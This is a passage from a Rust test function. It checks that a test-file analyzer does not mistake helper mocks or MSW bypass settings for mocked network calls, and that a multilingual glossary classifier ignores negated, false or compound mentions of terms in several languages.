    assert!(!hm_go, "W9-06 NewMockMetricsRecorder must NOT suppress real HTTP test");

    // W9-07: vi.mock helper module & MSW onUnhandledRequest: 'bypass'
    let (_, hm_vi, _) = eval_test_file_mock_flags(
        "order.test.ts",
        "vi.mock('./format', () => ({ formatOrderId: () => '1' }))\nit('fetches', async () => { const r = await fetch('https://api.example.com/orders'); expect(r.status).toBe(200); })\n",
    );
    assert!(!hm_vi, "W9-07 relative helper vi.mock must NOT flag real fetch test");
    let (_, hm_msw, _) = eval_test_file_mock_flags(
        "billing.test.ts",
        "const server = setupServer(http.get('https://api.example.com/health', () => HttpResponse.json({ ok: true })))\nserver.listen({ onUnhandledRequest: 'bypass' })\nit('bills', async () => { const r = await fetch('https://api.example.com/v1/billing'); expect(r.status).toBe(200); })\n",
    );
    assert!(!hm_msw, "W9-07 MSW onUnhandledRequest bypass for unmocked route must NOT flag as mocked");

    // W9-08 & W9-09: Multilingual glossary non-adjacent negations, soft hyphen, compounds
    let store = GlossaryStore {
        schema_version: 1,
        terms: vec![
            GlossaryTerm { term: "договор".into(), canonical_class: "ru_contract".into(), definition: "d".into(), ..Default::default() },
            GlossaryTerm { term: "contrat".into(), canonical_class: "fr_contract".into(), definition: "d".into(), ..Default::default() },
            GlossaryTerm { term: "عقد".into(), canonical_class: "ar_contract".into(), definition: "d".into(), ..Default::default() },
            GlossaryTerm { term: "契約書".into(), canonical_class: "jp_contract".into(), definition: "d".into(), ..Default::default() },
            GlossaryTerm { term: "灵石".into(), canonical_class: "spirit_stone".into(), definition: "d".into(), ..Default::default() },
            GlossaryTerm { term: "Große Straße".into(), canonical_class: "de_street".into(), definition: "d".into(), ..Default::default() },
            GlossaryTerm { term: "마석".into(), canonical_class: "ko_mana_stone".into(), definition: "d".into(), ..Default::default() },
        ],
    };
    for neg in [
        "Это предварительный черновик, а не подписанный договор",
        "Aucun contrat valide : ce faux contrat a été annulé.",
        "Attention: ceci est un faux contrat et non un contrat valide.",
        "Projet de contrat annulé, aucun contrat signé.",
        "لا يوجد عَقْد ساري، هذا عقد مزور بالكامل",
        "添付の契約書（案）をご確認ください",
        "这里并没有任何灵石",
        "Die Lieferung geht nicht an die Große Straße, sondern an das Lager am Hafen.",
        "가짜 마석 광산에서 나온 돌은 진짜 마석이 아닙니다.",
        "这片山谷下方发现了一座灵石矿",
        "대장장이가 연마석으로 칼을 갈았다",
    ] {
        let r = classify_text(&store, neg);
        assert!(
            r.canonical_classes.is_empty(),
            "W9-08/09 expected [] for {neg:?}, got: {r:?}"
        );
    }
    let sh = classify_text(&store, "Treffpunkt: Große\u{00AD}Straße 12, Berlin");
    assert_eq!(sh.canonical_classes, vec!["de_street"], "W9-09 soft-hyphen TitleCase street missed: {sh:?}");

    let _ = fs::remove_dir_all(&repo);
}
